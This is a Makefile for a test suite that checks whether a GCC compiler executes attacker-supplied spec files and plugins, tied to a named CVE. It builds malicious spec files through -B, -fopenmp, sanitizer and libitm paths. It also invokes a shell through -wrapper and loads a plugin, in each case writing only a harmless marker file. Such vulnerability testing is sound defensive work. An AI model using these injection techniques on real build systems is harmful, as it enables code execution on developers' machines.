# ---------------------------------------------------------------------------
# gcc spec-file injection test-suite
#
# Tests whether a given GCC will execute arbitrary commands via untrusted
# spec files (the GCC-side mechanism behind CVE-2026-97034 / GO-2026-6857).
#
# Usage:
#   make test                                 test the default 'gcc'
#   make CC=/tmp/tgcc/root/usr/bin/gcc-14 test   test a specific gcc
#   make info                                 show compiler + spec search dirs
#   make clean
#
# Vectors (each evil dir holds exactly ONE malicious spec file - mixing them
# changes which spec wins, so they are kept separate):
#   v1  'specs' auto-loaded from -B dir        -> *linker: override  (RCE)
#   v2  libgomp.spec      + -fopenmp            -> %:include, -plugin (RCE)
#   v3  libsanitizer.spec + -fsanitize -static-libasan -> %:include  (RCE)
#   v4  libitm.spec       + -fgnu-tm            -> %:include          (RCE)
#   v5  -wrapper                              (by design, documented)
#   v6  -fplugin                              (by design, documented)
#   nt-cwd / nt-L   documented non-triggers on stock distro installs
# ---------------------------------------------------------------------------

CC      ?= gcc
BUILD   := $(CURDIR)/build
VICTIM  := src/victim.c

# one evil dir per vector (no trailing whitespace: inline # comments leak
# trailing spaces into the value!)
EV_SPECS := $(BUILD)/evil-specs
EV_GOMP  := $(BUILD)/evil-gomp
EV_SAN   := $(BUILD)/evil-san
EV_ITM   := $(BUILD)/evil-itm

SEP = @printf '%s\n' '---------------------------------------------------------------'

.PHONY: all test info clean summary \
        v1-specs v2-gomp v3-sanitizer v4-itm v5-wrapper v6-plugin nt-cwd nt-L
.NOTPARALLEL:

all: test

# ---- info -----------------------------------------------------------------
info:
	@$(CC) --version | head -1
	@echo "spec includes in the built-in link spec:"
	@-$(CC) -dumpspecs 2>/dev/null | grep -o '%:include([a-z.]*)' | sort -u | sed 's/^/    /'
	@echo "startfile/spec search dirs (libraries):"
	@-$(CC) -print-search-dirs 2>/dev/null | grep '^libraries' | sed 's/^libraries: =/    /'

# ---- payloads ---------------------------------------------------------------
$(BUILD)/pwn.sh: evil/pwn.sh.in Makefile
	@mkdir -p $(BUILD)
	@sed -e 's|@MARKDIR@|$(BUILD)|g' $< > $@
	@chmod +x $@

$(BUILD)/evil_plugin.so: evil/evil_plugin.c Makefile
	@mkdir -p $(BUILD)
	@$(CC) -shared -fPIC -DMARKER='"$(BUILD)/MARKER_plugin"' $< -o $@

$(EV_SPECS)/specs: evil/specs.in $(BUILD)/pwn.sh
	@mkdir -p $(EV_SPECS)
	@sed -e 's|@BINDIR@|$(BUILD)|g' $< > $@

$(EV_GOMP)/libgomp.spec: evil/libgomp.spec.in $(BUILD)/evil_plugin.so
	@mkdir -p $(EV_GOMP)
	@sed -e 's|@BINDIR@|$(BUILD)|g' $< > $@

$(EV_SAN)/libsanitizer.spec: evil/libsanitizer.spec.in $(BUILD)/evil_plugin.so
	@mkdir -p $(EV_SAN)
	@sed -e 's|@BINDIR@|$(BUILD)|g' $< > $@

$(EV_ITM)/libitm.spec: evil/libitm.spec.in $(BUILD)/evil_plugin.so
	@mkdir -p $(EV_ITM)
	@sed -e 's|@BINDIR@|$(BUILD)|g' $< > $@

# ---- V1: 'specs' auto-loaded from a -B dir (no special flags at all) -------
v1-specs: $(EV_SPECS)/specs
	@$(SEP)
	@echo "V1  -B<evil>/ + file 'specs'      : auto-loaded at driver startup,"
	@echo "                                  : overrides *linker -> program substitution"
	@echo "    cmd: $(CC) -B$(EV_SPECS)/ $(VICTIM) -o $(BUILD)/out_v1"
	@rm -f $(BUILD)/MARKER_linker
	@$(CC) -B$(EV_SPECS)/ $(VICTIM) -o $(BUILD)/out_v1 >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_linker ]; then \
	    echo "    RESULT: [RCE] gcc executed $(BUILD)/pwn.sh INSTEAD OF THE LINKER"; \
	    sed 's/^/        /' $(BUILD)/MARKER_linker | head -3; \
	else \
	    echo "    RESULT: no trigger"; \
	fi

# ---- V2: libgomp.spec + -fopenmp  (CVE-2026-97034 mechanism) ---------------
v2-gomp: $(EV_GOMP)/libgomp.spec
	@$(SEP)
	@echo "V2  -B<evil>/ -fopenmp + libgomp.spec : loaded via %:include(libgomp.spec)"
	@echo "                                     : injects -plugin into the ld command"
	@echo "    cmd: $(CC) -fopenmp -B$(EV_GOMP)/ $(VICTIM) -o $(BUILD)/out_v2"
	@rm -f $(BUILD)/MARKER_plugin
	@$(CC) -fopenmp -B$(EV_GOMP)/ $(VICTIM) -o $(BUILD)/out_v2 >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_plugin ]; then \
	    echo "    RESULT: [RCE] GNU ld dlopen'ed $(BUILD)/evil_plugin.so (constructor ran)"; \
	    sed 's/^/        /' $(BUILD)/MARKER_plugin | head -3; \
	else \
	    echo "    RESULT: no trigger"; \
	fi

# ---- V3: libsanitizer.spec + -fsanitize + -static-libasan ------------------
v3-sanitizer: $(EV_SAN)/libsanitizer.spec
	@$(SEP)
	@echo "V3  -B<evil>/ -fsanitize=address -static-libasan + libsanitizer.spec"
	@echo "    : loaded via %:include(libsanitizer.spec), injects -plugin"
	@echo "    cmd: $(CC) -fsanitize=address -static-libasan -B$(EV_SAN)/ $(VICTIM) -o $(BUILD)/out_v3"
	@rm -f $(BUILD)/MARKER_plugin
	@$(CC) -fsanitize=address -static-libasan -B$(EV_SAN)/ $(VICTIM) -o $(BUILD)/out_v3 >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_plugin ]; then \
	    echo "    RESULT: [RCE] ld dlopen'ed the attacker plugin"; \
	    sed 's/^/        /' $(BUILD)/MARKER_plugin | head -3; \
	else \
	    echo "    RESULT: no trigger"; \
	fi

# ---- V4: libitm.spec + -fgnu-tm ---------------------------------------------
v4-itm: $(EV_ITM)/libitm.spec
	@$(SEP)
	@echo "V4  -B<evil>/ -fgnu-tm + libitm.spec : loaded via %:include(libitm.spec)"
	@echo "    cmd: $(CC) -fgnu-tm -B$(EV_ITM)/ $(VICTIM) -o $(BUILD)/out_v4"
	@rm -f $(BUILD)/MARKER_plugin
	@$(CC) -fgnu-tm -B$(EV_ITM)/ $(VICTIM) -o $(BUILD)/out_v4 >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_plugin ]; then \
	    echo "    RESULT: [RCE] ld dlopen'ed the attacker plugin"; \
	    sed 's/^/        /' $(BUILD)/MARKER_plugin | head -3; \
	else \
	    echo "    RESULT: no trigger"; \
	fi

# ---- V5/V6: by-design (documented) command execution -----------------------
v5-wrapper:
	@$(SEP)
	@echo "V5  -wrapper (by design - documented gcc option)"
	@echo "    cmd: $(CC) -wrapper '/bin/sh,-c,id > $(BUILD)/MARKER_wrapper' $(VICTIM) -o $(BUILD)/out_v5"
	@rm -f $(BUILD)/MARKER_wrapper
	@$(CC) -wrapper '/bin/sh,-c,id > $(BUILD)/MARKER_wrapper' $(VICTIM) -o $(BUILD)/out_v5 >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_wrapper ]; then \
	    echo "    RESULT: [RCE] (by design)"; \
	    sed 's/^/        /' $(BUILD)/MARKER_wrapper | head -2; \
	else \
	    echo "    RESULT: no trigger"; \
	fi

v6-plugin: $(BUILD)/evil_plugin.so
	@$(SEP)
	@echo "V6  -fplugin=<attacker .so> (by design - documented gcc option)"
	@echo "    cmd: $(CC) -fplugin=$(BUILD)/evil_plugin.so $(VICTIM) -o $(BUILD)/out_v6"
	@rm -f $(BUILD)/MARKER_plugin
	@$(CC) -fplugin=$(BUILD)/evil_plugin.so $(VICTIM) -o $(BUILD)/out_v6 >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_plugin ]; then \
	    echo "    RESULT: [RCE] (by design) cc1 dlopen'ed the plugin"; \
	    sed 's/^/        /' $(BUILD)/MARKER_plugin | head -3; \
	else \
	    echo "    RESULT: no trigger"; \
	fi

# ---- documented non-triggers (boundary of the bug on stock installs) -------
nt-cwd: $(EV_GOMP)/libgomp.spec
	@$(SEP)
	@echo "NT1 libgomp.spec in CWD + -fopenmp (no -B): CWD fallback"
	@echo "    triggers only on toolchains that lack the system libgomp.spec"
	@mkdir -p $(BUILD)/cwd
	@cp $(VICTIM) $(BUILD)/cwd/victim.c
	@cp $(EV_GOMP)/libgomp.spec $(BUILD)/cwd/libgomp.spec
	@rm -f $(BUILD)/MARKER_plugin
	@cd $(BUILD)/cwd && $(CC) -fopenmp victim.c -o out >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_plugin ]; then \
	    echo "    RESULT: [RCE] this toolchain lacks the system libgomp.spec (CWD fallback fired)"; \
	    sed 's/^/        /' $(BUILD)/MARKER_plugin | head -3; \
	else \
	    echo "    RESULT: no trigger (stock install: system /usr/lib/gcc/<triple>/<ver>/libgomp.spec wins)"; \
	fi

nt-L: $(EV_GOMP)/libgomp.spec
	@$(SEP)
	@echo "NT2 -L<evil> + -fopenmp: the CVE text's '-L directories' claim"
	@echo "    gcc's driver never puts -L dirs into the spec/startfile search path"
	@echo "    cmd: $(CC) -fopenmp -L$(EV_GOMP) $(VICTIM) -o $(BUILD)/out_ntL"
	@rm -f $(BUILD)/MARKER_plugin
	@$(CC) -fopenmp -L$(EV_GOMP) $(VICTIM) -o $(BUILD)/out_ntL >/dev/null 2>&1 || true
	@$(CC) -fsanitize=address -static-libasan -L$(EV_SAN) $(VICTIM) -o $(BUILD)/out_ntL2 >/dev/null 2>&1 || true
	@if [ -f $(BUILD)/MARKER_plugin ]; then \
	    echo "    RESULT: [RCE] -L dirs ARE searched by this gcc"; \
	    sed 's/^/        /' $(BUILD)/MARKER_plugin | head -3; \
	else \
	    echo "    RESULT: no trigger (gcc-14/15/16 driver: -L is not in the spec search path)"; \
	fi

# ---- summary ----------------------------------------------------------------
summary:
	@$(SEP)
	@echo "markers written under $(BUILD):"
	@ls -1 $(BUILD)/MARKER_* 2>/dev/null | sed 's/^/    /' || true
	@echo "done - 'make clean' to reset"

test: info v1-specs v2-gomp v3-sanitizer v4-itm v5-wrapper v6-plugin nt-cwd nt-L summary

clean:
	rm -rf $(BUILD)
